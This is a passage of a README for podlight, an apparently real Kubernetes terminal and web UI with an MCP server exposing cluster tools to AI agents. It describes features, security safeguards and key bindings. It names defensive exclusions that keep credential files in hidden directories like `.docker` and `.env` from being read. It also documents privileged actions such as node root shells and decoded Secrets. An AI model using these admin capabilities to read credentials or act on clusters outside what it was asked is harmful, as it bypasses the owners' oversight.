- `b` in `:pf` benchmarks a forward over HTTP: `requests=200 concurrency=10 method=GET path=/`. The report shows throughput, status codes, errors and latency (min, p50, p90, p99, max).

**Metrics** (from metrics-server)
- The header shows cluster usage as a percentage of allocatable, with a sparkline.
- Pod tables get `CPU`/`MEM` columns, and node tables get `CPU`/`%CPU`/`MEM`/`%MEM`.
- `m` opens line charts for a pod (with request/limit lines) or a node (with allocatable). `:top` does the same for the whole cluster.
- History is sampled every 5 seconds, and the last 15 minutes are kept.
- Pod metrics are fetched only for what is on screen: the namespace of the pod list, containers view or pod chart. Other views fetch node metrics only, and switching views fetches again right away.
- It reads `metrics.k8s.io/v1` where the cluster serves it, else `v1beta1`.
- Without metrics-server, the header shows `n/a` and everything else works as before.

**Local manifests**
- `:dir [path]` browses a local directory (default: the current one). It lists subdirectories and the YAML/JSON files, along with the objects each file holds.
  - `enter` opens a directory or shows a file.
  - `d` diffs a file against the cluster (`kubectl diff`).
  - `a` applies it after a confirm (`kubectl apply -f`).
  - `e` edits it in `$VISUAL`/`$EDITOR`, then offers to apply it.
  - A directory holding `kustomization.yaml`, `kustomization.yml` or `Kustomization` is marked `kustomize`, and kubectl's built-in kustomize works on it: `y` shows the built YAML (`kubectl kustomize`), `d` diffs it against the cluster (`kubectl diff -k`), and `a` builds it, then asks before `kubectl apply -k` with the number of objects it makes. When the directory shown is itself a kustomization, its title says so and `ctrl-p` offers the same for it. No flag that lets a build do more (plugins, Helm charts, files outside the kustomization) is passed.
- `:new KIND` writes a starter manifest (deployment, service, configmap, secret, job, cronjob, ingress, pvc, namespace, serviceaccount) in the current namespace. It opens the manifest in your editor and offers to apply it when you save and quit.
- Apply is refused in `--readonly`.

**History from Prometheus**
- `H` on a pod, workload, namespace or node prompts for a range (`30m`, `1h`, `6h`, `1d`, `7d`). It then charts CPU, memory and network over that range from Prometheus, with now/avg/min/max and the PromQL used.
- Prometheus is found automatically: a service named like `prometheus-server` or `*-prometheus`, reached through the API server's service proxy, so no port-forward is needed. To point elsewhere, set `PODLIGHT_PROMETHEUS_URL=http://host:port` (plain http, e.g. a port-forward; an IPv6 address in brackets, `http://[::1]:9090`).
- The queries use cAdvisor metrics (`container_cpu_usage_seconds_total`, `container_memory_working_set_bytes`, `container_network_*`).

**Pulses**
- `:pulses [ns]` is a live dashboard. It resamples every 5 seconds and keeps a 10-minute trend.
  - The top shows cluster CPU and memory.
  - Below are cards for pods, deployments, statefulsets, daemonsets, jobs, PVCs, nodes and recent warning events. Each card shows how many objects are healthy, with a sparkline of the faults.
- The arrows select a card, and `enter` opens that kind with only its faults shown.

**Notifications**
- With `notify:` in the config file, or `:notify` for the session, podlight tells you about new problems in the namespace on screen while you work elsewhere: Warning events with the reasons `BackOff` (crash loops, image pull back-off), `Failed`, `FailedScheduling`, `FailedMount`, `Unhealthy`, `Evicted`, `OOMKilling`, `FailedCreate` and `NodeNotReady`, from the moment notifications start. The watch follows the namespace (or set, or all) of the view on top.
- How: `bell` rings the terminal bell; `terminal` sends the terminal's notification escape (OSC 9: iTerm2, WezTerm, Ghostty, Windows Terminal and kitty show it, over SSH too); `desktop` uses `osascript` on macOS or `notify-send` on Linux, and uses `terminal` instead over SSH or when the notifier is missing (a flash says why). Off by default.
- One notification per object and reason every 10 minutes, and at most one every 15 seconds: more in that time are joined (`3 new problems in shop: web-1 BackOff, ...`). The text is cut to 200 characters, with control characters removed.
- While on, the footer shows `🔔` (`N` in the mono, green-screen and amber-screen themes) and a flash shows each notification. `:notify off` stops them at once, and `:notify save` writes the `notify:` line of the config file, leaving the rest as it is. Events while a shell or an editor has the terminal are not told afterwards. It only reads, so read-only mode allows it.

**History**
- `:history [read|write|command]` lists what podlight did, newest first, across sessions. In the view, `t` switches between all, reads, writes and commands, `/` filters (e.g. `/delete`), and `enter` shows the full request or command line.
  - **write**: every API request that is not a GET, recorded where it leaves the client, so nothing that changes the cluster is missed. It also records kubectl and helm commands that change things (exec, edit, apply, cp, rollback).
  - **read**: each view you open (lists, YAML, describe, logs, charts), with the kubectl command that reads the same data. Refreshes are not recorded.
  - **command**: the `:` commands you typed.
- The history is appended to `~/.local/state/podlight/history.jsonl` (or under `$XDG_STATE_HOME`), readable only by you; past 4 MiB it moves to `history.jsonl.1`. Set `PODLIGHT_HISTORY` to another path, or to `off` to keep it in memory only. Write entries record the request path, not the body sent.

**Web UI**
- The same cluster in a browser: `podlight web` serves it on its own, `podlight --web` serves it while the terminal UI runs, and `:web` starts it from the terminal UI (`:web stop` stops it). It opens your browser unless you pass `--no-open`.
- It serves `http://127.0.0.1:7777` (another free port if 7777 is taken, or `--port N`).
- What the page covers so far:
  - It opens on the **Overview**: health grade and weakest kinds, nodes, pods, cluster CPU/MEM, every node's usage, monthly and idle cost, and the problems to fix (click one to open its object). The doctor and cost scans behind the Overview, Doctor and Cost pages are kept for a minute, so moving between them does not scan the cluster again; the refresh button (`r`), and any change made from the page, scan anew (changes made by MCP or the terminal UI show within the minute). For one namespace whose pods a list on the page is polling, cost averages pod usage over the metrics kept (up to 15 minutes), as the terminal UI does; otherwise it uses one sample.
  - **Pulses**: health per kind every 5 seconds, with fault trend lines and cluster CPU/MEM.
  - **Xray**: a namespace's workloads as a tree colored by health, down to pods, containers and what they use, the broken branches open; pick a kind, open and close nodes, click one to open it. Every 5 seconds.
  - A sidebar with workload kinds, tools and every resource the cluster serves (CRDs included). Pick a context and namespace at the top; **several…** in the namespace box (or `pods shop,shop-db` in **Find a resource**) lists several namespaces together, with a NAMESPACE column and a message naming any that could not be listed; Events, Doctor, Cost, Overview, Pulses, Xray, Helm and Who can take one namespace or all.
  - Sortable, filterable tables, kept live by watching the API server (the title says `● live`; lists that cannot be watched, or with auto off, poll every 5 seconds). Click a row for its YAML, describe, events and logs. Logs stream and merge several pods by time, with container, since, previous, timestamps and filter options, pretty JSON and a jq filter.
  - Restart, scale and delete, each confirmed first. **More…** has the rest of the terminal UI's actions for the kind: roll back a Deployment (or its owner to a ReplicaSet), set images, CPU/memory requests and limits in a form: a card per container with a stepper for each request and limit (− and +, or ↑ and ↓ in the field), common values to click, **= request** for a limit, the value it opened with next to a changed one, problems shown in place and the kubectl command for the new values (a pod is resized in place), cordon, uncordon and drain a node, trigger, suspend and resume a CronJob, kill a pod (grace period 0), force-finalize an object stuck deleting, and download a kubeconfig for a ServiceAccount with a short-lived token. Every confirm shows the kubectl command that does the same.
  - The **Edit** tab edits an object's YAML in the page and saves it whole; if the object changed since it was loaded, the save is refused (resourceVersion), so nothing is overwritten.
  - A ConfigMap's or Secret's **Data** tab shows its keys and values (a Secret's base64-decoded, also in `--readonly`) and edits them: change a value, **Add key**, delete a row, then **Save…** lists what changed and sends only those keys with the resourceVersion read, so a change made meanwhile is refused (as `v` does). Binary keys are shown as read-only rows; in `--readonly` the tab only reads.
  - A pod's **Files** tab downloads a file from a container, or uploads one (up to 64 MiB), through the exec API, so kubectl is not needed. Uploads check the size that arrived.
  - A pod's **Terminal** tab opens a shell, attaches to the main process, or adds an ephemeral **debug** container (busybox, or `PODLIGHT_DEBUG_IMAGE`, asked first) sharing the target's processes. It runs in the page through the API's exec/attach WebSocket, so kubectl is not needed. It is refused in `--readonly`.
  - **Port-forward** on a pod or service takes `LOCAL:REMOTE` pairs (`:REMOTE` picks a free local port; empty uses the `podlight.io/port-forwards` annotation, else the first port). The Port-forwards page lists them with their errors, opens them, runs the HTTP benchmark, and stops them. They work in `--readonly`, as in the terminal UI.
  - Pod and node tables get live **CPU/MEM** columns from metrics-server (nodes also %CPU/%MEM), sortable. A pod or node's **Metrics** tab charts its last 15 minutes against its requests and limits (or the node's allocatable), and **Cluster metrics** charts the whole cluster. The web UI keeps this history itself while it runs, polling nodes every 5 seconds and pods only for the namespaces the page is showing.
  - The **History** tab charts CPU, memory and network from Prometheus for a pod, workload, namespace or node over 30m to 7d, as `H` does in the terminal (found through the service proxy, or `PODLIGHT_PROMETHEUS_URL`); `ctrl-k` shows the PromQL.
  - **RBAC**: a Role's or ClusterRole's **Rules** tab, a binding's **Subjects** (click the role for its rules, a subject for its policies), and a ServiceAccount's **Policies**, everything it is granted binding by binding. **Who can** lists the subjects allowed a verb on a resource in the namespace, as `:who-can`.
  - A workload's **Vulns** tab scans its images with trivy or grype on this machine (`PODLIGHT_SCANNER` picks one), worst first, as `V`.
  - **Manifests** browses the `.yaml`/`.yml`/`.json` files of a directory on this machine (only manifest files, under the directory podlight started in or `$PODLIGHT_MANIFEST_ROOT`, and not in hidden directories such as `.docker`: credential files are JSON or YAML too), shows their objects, and diffs or applies them with kubectl, as `:dir`. A `kustomize` directory (or the directory shown, when it is one) opens with **Build** and **Diff** tabs and an **Apply** button (`kubectl kustomize`, `diff -k`, `apply -k`). The page and MCP refuse a kustomization that reads a hidden file (a generator's `envs: [.env]`) or a file outside that directory, or that uses `generators`/`transformers`/`validators`, and show `<redacted>` for the values of the Secrets a build makes. **New from template…** opens a starter manifest to edit in the page, diff and apply, as `:new`; nothing is written to disk.
  - The **config file** applies to the page too: type an alias in **Find a resource** and press Enter (`sys` → `pods kube-system`), hotkeys and plugin keys work on the page (before the built-in keys, as in the terminal), custom columns shape the lists (**Columns…** on a list picks and orders them, with Save, Reset and Cancel, and saves them as `columns:` like `O`, also in read-only mode), and the theme (with the skin's colours over it) colours the page; the **Config** page has a theme picker, with a sample of every theme (a pods table with the selected, warning and failing rows, keys, badges and a button, drawn by the page's own styles) to click, that shows a theme at once and saves it as `theme:` (or type `theme NAME` in **Find a resource**), also in read-only mode, since it changes no cluster (the `terminal` theme keeps the page's own light and dark). **Plugins…** in an object's panel runs a plugin on this machine without a terminal and shows its output (a minute at most; plugins that need a terminal belong in the terminal UI). The **Config** page lists what the file sets and edits it, checked before saving. The file is read again whenever the page loads it.
  - Every object's **Relations** tab shows its owner (click to walk up the chain), the pods that use a ConfigMap, Secret, PersistentVolumeClaim or ServiceAccount, and the xray tree of a workload, service or pod.
  - **Helm releases**, read from helm's storage Secrets (no helm binary needed): each release's revision history, and any revision's values and rendered manifest. Roll back (to the previous revision, or to any revision in the history) and uninstall run `helm`, are confirmed first, and are refused in `--readonly`. **Install chart…** searches the added repositories and installs with the values edited on the page; a release's **Edit values / upgrade** upgrades it (to the same or another chart version) with edited values; the **Helm repositories** page adds, updates and removes repositories. Each shows the helm command in its confirm, and all but updating the indexes are refused in `--readonly`.
  - A Deployment's, StatefulSet's or DaemonSet's **Revisions** tab lists its revisions (age, change cause, images) and diffs one with the one before, or two checked ones; a Helm release's **Diff** tab (and a **Diff** button per revision in its history) diffs a revision's values or manifest with the one before, as `=` does.
  - A pod's, Deployment's, StatefulSet's, DaemonSet's, ReplicaSet's or Job's **Why** tab (also a Gateway's, route's, Ingress's and autoscaler's) says why it is not running, with the same findings as `!` (the next steps name the page's buttons), and **Check again**.
  - A pod's **Network** tab shows the NetworkPolicies that select it, as `:policies` does; the NetworkPolicies list has a **Reach** form (pod A, pod B, port) that answers as `:reach`, with its kubectl commands.
  - Events, doctor (grade, score, findings that open their object), cost (per workload or namespace) and history.
  - **Right-size**: requests suggested from measured usage, with a window field; a row shows its values, and **Apply…** opens the CPU/memory form with the suggestion filled in.
  - **Deprecated APIs**: what the next Kubernetes (or the version typed in its field) removes that Helm releases, last-applied configuration or API clients still use; a row opens the release or the object.
  - `ctrl-k` shows the kubectl command behind the view, as in the terminal.
  - The rest of the terminal UI's features are planned (see [ROADMAP.md](ROADMAP.md)).
- Security:
  - It listens on 127.0.0.1 only, and every request needs the random token in the URL podlight prints. The page trades the token for an HttpOnly, SameSite=Strict cookie.
  - Other host names are refused (against DNS rebinding), and changes must come from the page's own origin.
  - `--readonly` refuses changes here too (actions, edits, Helm install, upgrade, rollback and uninstall, adding and removing Helm repositories, applying manifests, plugins marked `dangerous`, saving the config file, terminals and file copies), and the page hides their buttons and tabs.
- Reads from the page go to the history tagged `web:`. Writes are recorded like any other.
- The web UI keeps its own connection: switching context on the page does not switch the terminal UI. Its tabs share that connection, so when one tab switches context, the others say so, stop refreshing and cannot change anything until you press **Show CONTEXT** there; an edit you have open stays.
- **Manage…** beside the context box lists the kubeconfig's contexts (kubectl's default and the page's own marked) to rename, delete (with the cluster and user no other context uses), set as kubectl's default, or add from pasted kubeconfig text (file paths in it must be absolute), as `:ctx` does, with the same backup. Read-only mode only lists them.
- Stopping it (`:web stop`, or ctrl-c for `podlight web`) also ends its log streams, terminals and port-forwards.

**MCP server** (for AI agents)
- AI agents such as Claude Code call podlight's features as [MCP](https://modelcontextprotocol.io) tools: `:mcp` starts the server from the terminal UI and shows its call log, `podlight --mcp` starts it with the terminal UI, and `podlight mcp` serves it on its own. The terminal UI stays usable while it runs, and it keeps serving until `:mcp stop` or podlight exits.
- It serves `http://127.0.0.1:7787/mcp` (Streamable HTTP; `--mcp-port N`, or `--port N` for `podlight mcp`). Connect Claude Code once with the command `i` shows (`c` copies it):
  `claude mcp add --transport http podlight http://127.0.0.1:7787/mcp --header "Authorization: Bearer TOKEN"`
- Clients that start the server themselves use stdio: `podlight mcp --stdio [--context NAME] [--readonly]`.
- Tools (67, grouped):
  - **Cluster and objects**: cluster info, contexts and switching (the MCP server's own connection), API resources, list any resource (kubectl's columns, with CPU/MEM for pods and nodes), every workload in one table, get as YAML or JSON, describe, events, logs (merged across a workload's pods, with a line filter and a jq filter over JSON lines), containers, decoded Secrets, relations (owner, used-by, xray).
  - **Health and usage**: why a pod or workload is not running (findings with evidence and the tool to call next; agents are told to call it first), doctor, xray (a namespace's workloads as a tree with `[warn]`/`[error]` on what is broken), cost (one metrics-server reading, or `sample_seconds` (10 to 30) to average readings taken every 5 s; the call takes that long), top, pulses, Prometheus history, what changed before something broke (`timeline`), Argo CD and Flux objects (`gitops`; `why` takes them too), what draining a node would do (`drain_check`), deprecated APIs before an upgrade (with the table's version and the checks that could not run), the NetworkPolicies of a pod or namespace, whether pod A may reach pod B on a port (worked out from the policies, with what is missing), and requests suggested from measured usage (`rightsize`; apply them with `set_resources`).
  - **RBAC, Helm, images**: rules, subjects, policies and who-can; Helm releases, history, values and manifests, diffs between two revisions of a workload or Helm release, charts in the added repositories and the repositories themselves; image vulnerability scans.
  - **Local manifests**: browse a directory, read a file or build a kustomization, starter templates, diff a file or kustomization against the cluster.
  - **Other**: podlight's history, port-forwards (start, list, stop) and the HTTP benchmark, plugins from the config file, color themes (list, and set: writes only the config file's `theme:` line, so read-only mode allows it).
  - **Changes**: delete, kill a pod (grace period 0), scale, restart, rollback, set image, set resources, edit a ConfigMap's or Secret's data as plain keys and values (refused if it changed meanwhile), node cordon/uncordon/drain, CronJob trigger/suspend/resume, force finalize, replace an object's YAML (refused if it changed meanwhile), apply a manifest or kustomization, Helm install, upgrade, rollback and uninstall, add a Helm repository, exec a command, read and write a file in a pod, ServiceAccount kubeconfig, run a plugin. Write tools are marked destructive, so clients ask before calling them.
- The **MCP tools view** (`:mcp tools`, or `t` in the MCP view) lists every tool with whether it is on and whether it reads or writes. `enter` (or `space`) turns the selected tool on or off, `W` turns every write tool off (or back on), `a` turns every tool on, and `r` turns MCP read-only on or off. Each change is saved to the `mcp:` section of the [config file](#config) (the rest of the file is kept as written) and applies to a running server at once. `--readonly` refuses these changes, as the web UI does.
- The web UI's **Config** page has the same switches: a checkbox per tool, read-only, **Write tools off/on** and **All on** (refused in `--readonly`).
- Every running MCP server, in the terminal UI, headless or on stdio, reads the config file again within 2 seconds of a change, from any of these or from an editor. A turned-off tool is refused at once, and clients are sent `notifications/tools/list_changed` (over the HTTP event stream a client opens with `GET /mcp`, or on stdout for stdio), so agents such as Claude Code pick up the new tool list without reconnecting. If the file gets an error, the server keeps its last good settings and says so in the MCP view.
- The **MCP view** (`:mcp`) lists every call live, newest first: time, client, method, tool, arguments, result and duration. `enter` shows a call in full (arguments and answer), `i` how to connect, `c` copies the `claude mcp add` command. The footer shows a magenta `MCP` badge with the call count while it runs.
- Calls are kept in `~/.local/state/podlight/mcp.jsonl` (or under `$XDG_STATE_HOME`), readable only by you, and the view shows the last 2000. The file leaves out what can hold secret values: decoded Secrets, command output and files from pods, Helm values and manifests, and the Secret data, manifests and file contents an agent sends (alpha.20 and older wrote the first 300 characters of those: delete `mcp.jsonl` and `mcp.jsonl.1` if agents wrote Secrets with them). Set `PODLIGHT_MCP_LOG` to another path, or to `off` to keep them in memory only. What a tool reads or changes in the cluster also goes to the history, as from the terminal UI.
- Security:
  - It listens on 127.0.0.1 only, and every request needs `Authorization: Bearer TOKEN`. The token is kept in `~/.local/state/podlight/mcp-token` (mode 0600), so a client set up once keeps working after restarts; `PODLIGHT_MCP_TOKEN` sets it instead.
  - Other host names are refused (against DNS rebinding), and so are browser requests from other origins.
  - `--readonly`, `:mcp ro` or `mcp.readonly: true` in the [config file](#config) hides the write tools and refuses them if called.
  - The config file's `mcp.tools` and `mcp.disable` choose which tools agents get; turned-off tools are hidden and refused. `podlight mcp --list` names them all, and `i` in the MCP view shows how many are on.
- It has its own connection: `use_context` switches the MCP server, not the terminal UI.

**Deprecated APIs** (before a cluster upgrade)
- `:deprecations [VERSION] [ns|all]` (or `:deprecated`) lists what the target version removes that is still used here. The target is the release after the server's (from `/version`) unless you give one (`:deprecations 1.34`); every removal at or before it counts, so an upgrade that skips minors is covered, and so is an API already removed that something still uses.
- The API server converts stored objects to every version it serves, so a list does not tell how they were written. Three checks do:
  - **helm**: the deployed revision of each release (one Secret per release, labeled `status=deployed`), each manifest document's `apiVersion` and kind. `helm upgrade` fails on these.
  - **applied**: the `kubectl.kubernetes.io/last-applied-configuration` annotation of each kind in the table that the cluster still serves, read from metadata-only lists. Cluster-scoped kinds are read with `all` only; Events are not read.
  - **requests**: the API server's `apiserver_requested_deprecated_apis` metric from `GET /metrics`, with the request count from `apiserver_request_total`. Both count since the API server started, so a client fixed since then still shows until it restarts. It covers CRD versions marked deprecated too (REMOVED IN `not planned`). Without permission to read `/metrics`, the view says so and the other checks still run.
- Columns: SOURCE, OBJECT, API, REMOVED IN, REPLACE WITH and NOTE (what changes on the way, e.g. HPA `autoscaling/v2beta2` → `v2`), sorted by removal. The title gives the target and the newest Kubernetes the built-in table was checked against (`table checked through 1.38`); a box above says which checks ran, `nothing found that 1.38 removes`, and that removals after the table's version are not known.
- Enter on a helm row opens the release's history, on an applied row the object's YAML; `d` describes it. The table is the official [deprecation guide](https://kubernetes.io/docs/reference/using-api/deprecation-guide/), built in, so it works offline.
- The web UI has a **Deprecated APIs** page with a target version field, and MCP a `deprecated_apis` tool.

**NetworkPolicies** (who may reach a pod)
- `:policies` on a selected pod (or its containers), or `:policies POD [-n NS]` (`ns/name` works too), opens `NetPol(pod/NAME)`: for **Ingress** and **Egress**, whether the pod is isolated (a policy of its namespace selects it with that policy type) and each selecting policy with its rules written out, e.g. `from pods app=frontend in namespaces team=shop, on TCP 8080`. A policy that isolates without rules says `denies all ingress`. When isolated, only what some rule of some selecting policy allows gets through.
- `:reach A B PORT[/PROTO]` says whether pod A may reach pod B (`ns/name`, or `name` in the current namespace; the port is a number or B's container port name; TCP by default): `allowed` only when A's egress and B's ingress both allow it, with the policies that decide each side and, on a denial, what each allows and what is missing (`policy api-allow allows only from pods app=frontend in shop, on TCP 80; A has app=batch`). A Service's name gets a hint naming its pods.
- `:policies` with no pod selected (or `:policies all`, `:policies -n NS`) lists the policies, as `:netpol` (the resource's short name) does; `enter` on one lists the pods it selects (its podSelector as a label selector).
- Selectors (matchLabels and matchExpressions), namespaceSelector with or without podSelector, ipBlock with `except` (IPv4 and IPv6, against pod IPs), named ports, `endPort` and protocols are worked out by podlight. Namespace labels are read only when a policy has a namespaceSelector. Host-network pods (policies do not apply to them) and pods without an IP yet are said.
- It is what the policies say, not a test: nothing is sent, and the cluster's network plugin must enforce them (some do not, and that cannot be told from the API), as the top of each view says. `ctrl-r` works it out again; `ctrl-p` has **Network policies of this pod** and **Can this pod reach…** (which fills in `:reach` with the pod).
- The web UI has a **Network** tab on pods and a **Reach** form on the NetworkPolicies list, and MCP the `network_policies` and `can_reach` tools.

**Right-sizing** (requests from measured usage)
- `:rightsize [ns|all] [-w WINDOW]` (or `:rs-suggest`) suggests the CPU and memory requests of each container of the Deployments, StatefulSets and DaemonSets in scope, from what it used:
  - From **Prometheus** when there is one (found as `H` finds it, or `PODLIGHT_PROMETHEUS_URL`), over 7 days (`-w 1d`, at most `30d`): CPU is the 95th percentile of the 5-minute rate, memory the maximum working set, and the pods of a workload (those replaced within the window too) are joined by the highest.
  - Otherwise (or when Prometheus fails, or has no container series for the scope) from **metrics-server**, sampled every 15 seconds while the view is open: suggestions show `~` and the WINDOW column the time sampled (`~ 4m`); nothing is suggested before 2 minutes, and the title says it gets better with Prometheus.
- The suggested request is the usage × 1.15, rounded up (CPU to 5m below 100m, else 10m, at least 10m; memory to 1Mi below 128Mi, else 8Mi, at least 16Mi). A request within 20% of it shows `ok`; a container without one always gets a suggestion; a resource with no usage measured gets none (`-`). A memory limit below the request or below the maximum × 1.3 is raised to the maximum × 1.3 (a higher limit is kept); CPU limits are not changed, and a CPU request is capped at the CPU limit (the row then notes the container is throttled at it).
- Columns: WORKLOAD, CONTAINER, PODS, CPU REQ/P95/SUGGEST, MEM REQ/MAX/SUGGEST, MEM LIM (`→` the raised limit), SAVING (per month for all its pods, priced as `:cost` prices them, with a minus sign for a raise), WINDOW (`3d of 7d` for a younger workload) and NOTE (`HPA scales on CPU`: a lower request makes it scale out sooner). Rows that would change come first, by saving. Jobs and CronJobs are left out, and so are init containers.
- `enter` or `R` opens the CPU/memory form for that workload with the suggestion in that container's fields, each beside the old value; applying goes through the form (read-only mode refuses it there). `ctrl-r` reads again; `ctrl-k` shows the PromQL (or the metrics-server request) and the `kubectl set resources` line of the selected row.
- The web UI has a **Right-size** page (its **Apply…** opens the same form), and MCP a `rightsize` tool.

**Reports** (also available as CLI subcommands)
- **Doctor** scans for problems and risky configuration and grades the cluster from A to F: `:doctor [ns|all]`, or `podlight doctor`. See [Doctor](#doctor).
- **Cost** estimates what each workload or namespace costs per month and how much of it is requested but idle: `:cost [ns|all]`, or `podlight cost`. See [Cost](#cost).

</details>

## Keys

<details>
<summary>Every key and command</summary>

**General**

| Key | Action |
| --- | --- |
| `ctrl-p` | action menu and command palette (type to search, enter runs) |
| `ctrl-k` | how this view gets its data, as kubectl commands |
| `tab` / `shift-tab` at `:` | fill in the highlighted completion / walk the list up (`→` takes the dim rest) |
| `:web` / `:web stop` | open the web UI in the browser (starting its server) / stop it |
| `:mcp` / `:mcp ro` / `:mcp stop` | start the MCP server for AI agents (read-only) and show its calls / stop it |
| `:mcp tools` | turn MCP tools on or off, and MCP read-only (saved in the config file) |
| `:pods`, `:deploy kube-system`, `:svc all` | open a resource (with an optional namespace) |
| `:overview [ns]` | home screen (`D` full doctor report, `$` full cost report, Enter describes a problem) |
| `:ctx` / `:ctx NAME` | list or switch contexts |
| `:ctx add PATH` | add the contexts of a kubeconfig file to yours |
| `:theme` / `:theme NAME` | color themes: `j/k` previews one, `enter` uses it and saves it as `theme:` in the config file, `esc` goes back to the one before |
| `:pf` | list active port-forwards (`enter` opens in the browser, `b` benchmarks, `ctrl-d` stops one) |
| `:events` / `:warnings` | events, newest first / warnings only |
| `:who-can VERB RESOURCE` | subjects allowed to do it |
| `:policies [POD] [-n NS]` | the NetworkPolicies of a pod (or the one selected): isolation and rules both ways; with no pod, the policy list (Enter: the pods a policy selects) |
| `:reach A B PORT[/PROTO]` | whether pod A may reach pod B on the port, worked out from the NetworkPolicies, with what is missing |
| `:workloads [ns\|all]` | deployments, statefulsets, daemonsets, jobs and cronjobs in one table, each row with its kind's keys |
| `:xray [kind] [ns\|all]` | workloads as a live tree colored by health (`→`/`←` open/close, `*` open all below, `ctrl-z` problems only; each node takes its kind's keys) |
| `:helm [ns\|all]` | Helm releases (Enter history, `v` values, `m` manifest, `r` rollback, `e` edit values and upgrade, `U` upgrade to another version, `i` install, `ctrl-d` uninstall) |
| `:diff KIND/NAME [FROM [TO]]` | diff two revisions of a deploy, sts, ds, rs or Helm release (`helm/NAME`, add `manifest` for its manifest); in a Helm history, `=` diffs a revision with the one before, or two marked ones |
| `:charts [term]` | charts in the added Helm repositories (Enter installs, `v` default values) |
| `:repos` | Helm chart repositories (`a` add, `u` update, `ctrl-d` remove) |
| `:top` | cluster CPU/MEM charts |
| `:doctor [ns\|all]` | health scan. `v` cycles the levels shown; Enter or `d` describes the object, `y` shows its YAML, `!` says why a pod or workload is not running; `ctrl-r` rescans |
| `:timeline [ns\|all] [-s 6h]` | what changed and broke, newest first: of the selected object, or of a namespace |
| `:gitops [ns\|all]` | Argo CD and Flux: sync and health, failing first. Enter lists what one manages, `!` why it fails, `s` sync, `r` refresh, `z` suspend/resume, `v` the Helm release of a HelmRelease |
| `:deprecations [1.34] [ns\|all]` | APIs the next Kubernetes (or the version given) removes that are still used (alias `:deprecated`); Enter opens the Helm release or the object's YAML, `d` describes the object |
| `:rightsize [ns\|all] [-w 7d]` | requests suggested from measured usage (alias `:rs-suggest`); Enter or `R` opens the CPU/memory form with the suggestion, `d` describes, `y` YAML |
| `:cost [ns\|all]` | monthly cost estimate. `b` switches between per-namespace and per-workload; Enter opens a namespace or describes a workload; `C`/`M` sort by cost or idle cost |
| `/` | filter the table (a regex, any case) or search text (`/!x` inverse, `/-f x` fuzzy, `/-l sel` label selector) |
| `ctrl-z` | toggle faults only |
| `[` / `]` | back / forward through the views opened with `:` commands |
| `-` | flip between the last two views |
| `up` / `down` at `:` | recall earlier commands |
| `ctrl-s` | save the table as CSV, as shown (filter, sort, columns), to the dump dir |
| `Y` / `ctrl-y` | copy the name / namespace/name (in text views `Y` copies everything) |
| `esc` | clear the filter, then the marks, or go back |
| `?` | help |
| `:mouse [on\|off]` | mouse on or off for this session (no argument toggles) (wheel, click, header click sorts, double click opens, right click: action menu) |
| `:notify [off\|bell\|terminal\|desktop\|save]` | notifications of new warnings and crash loops for this session (no argument: the current one; `save` keeps it in the config file) |
| `:q`, `ctrl-c` | quit |

**Tables**

| Key | Action |
| --- | --- |
| `j/k` `g/G` `PgUp/PgDn` | move |
| `enter` | drill down |
| `d` `y` `e` | describe, YAML, edit |
| `ctrl-d` | delete (the marked rows, or the selected one) |
| `space` | mark or unmark a row |
| `0` | all namespaces |
| `1`–`9` | favorite namespaces: the config's `favorites`, or else the namespaces visited with this context, in the order first seen (the header lists the first eight) |
| `N` `A` `C` `M` `w` | sort by name, age, CPU, memory; wide columns |
| `<` `>` `S` | sort by the previous / next column; reverse the order |
| `O` | choose, order and save the list's columns |
| `m` | CPU/MEM charts for a pod or node |
| `i` | show or hide the details pane |
| `shift-↓` / `shift-↑` | scroll the details pane |
| `ctrl-r` | refresh now (lists again and restarts the watch) |

**By resource**

| Resource | Key | Action |
| --- | --- | --- |
| Pod, container | `l` `p` | logs, previous logs |
| Pod, container | `a` | logs of every container |
| Pod, container | `s` | shell |
| Pod, container | `T` | attach |
| Pod, container | `ctrl-t` | copy files in or out |
| Pod, workload | `V` | vulnerability scan of the images (trivy or grype) |
| Pod, container | `D` | debug with an ephemeral container |
| Pod, container, Service | `F` | port-forward, prompting for `LOCAL:REMOTE` |
| Deployment, StatefulSet, DaemonSet, ReplicaSet, Job, Service | `l` `p` | logs of all its pods |
| Deployment, StatefulSet, ReplicaSet | `s` | scale |
| Deployment, StatefulSet, DaemonSet | `r` | rollout restart |
| Deployment | `u` | roll back to the previous revision |
| Deployment, StatefulSet, DaemonSet | `=` | diff the current revision with the one before |
| ReplicaSet | `=` | diff with the Deployment's current revision (two marked: with each other) |
| ReplicaSet | `u` | roll the owning Deployment back to this ReplicaSet |
| Pod, container, Deployment, StatefulSet, DaemonSet, ReplicaSet, Job | `!` | why it is not running (`ctrl-r` in the view checks again) |
| Gateway, routes, Ingress | `!` | where a request stops on its way to a pod |
| HorizontalPodAutoscaler, ScaledObject | `!` | why it does not scale |
| NetworkPolicy | Enter | the pods it selects |
| Pod, Deployment, StatefulSet, DaemonSet, ReplicaSet, CronJob | `I` / `R` | set image / resize CPU and memory |
| Node | `c` `u` `n` | cordon, uncordon, drain: shows what it would do, and `enter` there drains (`r` is restart everywhere else, so drain has its own key) |
| Node | `s` | root shell (temporary privileged pod) |
| CronJob | `t` `s` | run now, suspend or resume |
| Secret | `x` | show decoded values |
| ConfigMap, Secret | `v` | edit the data as keys and values in `$EDITOR` |
| any | `o` | jump to the owner |
| any | `E` | events of the object |
| any | `ctrl-x` | force finalize (only while it is being deleted) |
| Pod | `K` | kill: delete at once (grace period 0) |
| ServiceAccount | `K` | write a kubeconfig with a fresh token |
| Role, ClusterRole, RoleBinding, ClusterRoleBinding, ServiceAccount | `enter` | rules / subjects / policies |
| Event | `enter` / `W` | go to the object / warnings only |
| Deployment, StatefulSet, DaemonSet, ReplicaSet, Job, CronJob, Service, Pod | `X` | xray view of the object |
| ConfigMap, Secret, PersistentVolumeClaim, ServiceAccount | `U` | pods that use it |

**Logs and text views**

| Key | Action |
| --- | --- |
| `j/k` `space` `g/G` | scroll |
| `/` `n` `N` | search (a regex, any case), next match, previous match; in logs `/` keeps only the matching lines and `/!text` the others |
| `f` | follow (logs) |
| `w` | wrap lines |
| `t` | show or hide timestamps (logs) |
| `0` `1`–`5` | last 500 lines; last 1m, 5m, 15m, 30m, 1h (logs) |
| `J` | pretty JSON lines on or off (logs) |
| `\|` | jq filter over JSON lines, `↑`/`↓` for earlier ones, empty turns it off (logs) |
| `ctrl-s` | save to a file |
| `u` | in a diff: roll back to the left-hand revision (Deployment or Helm release), after a confirm |

</details>

## Doctor

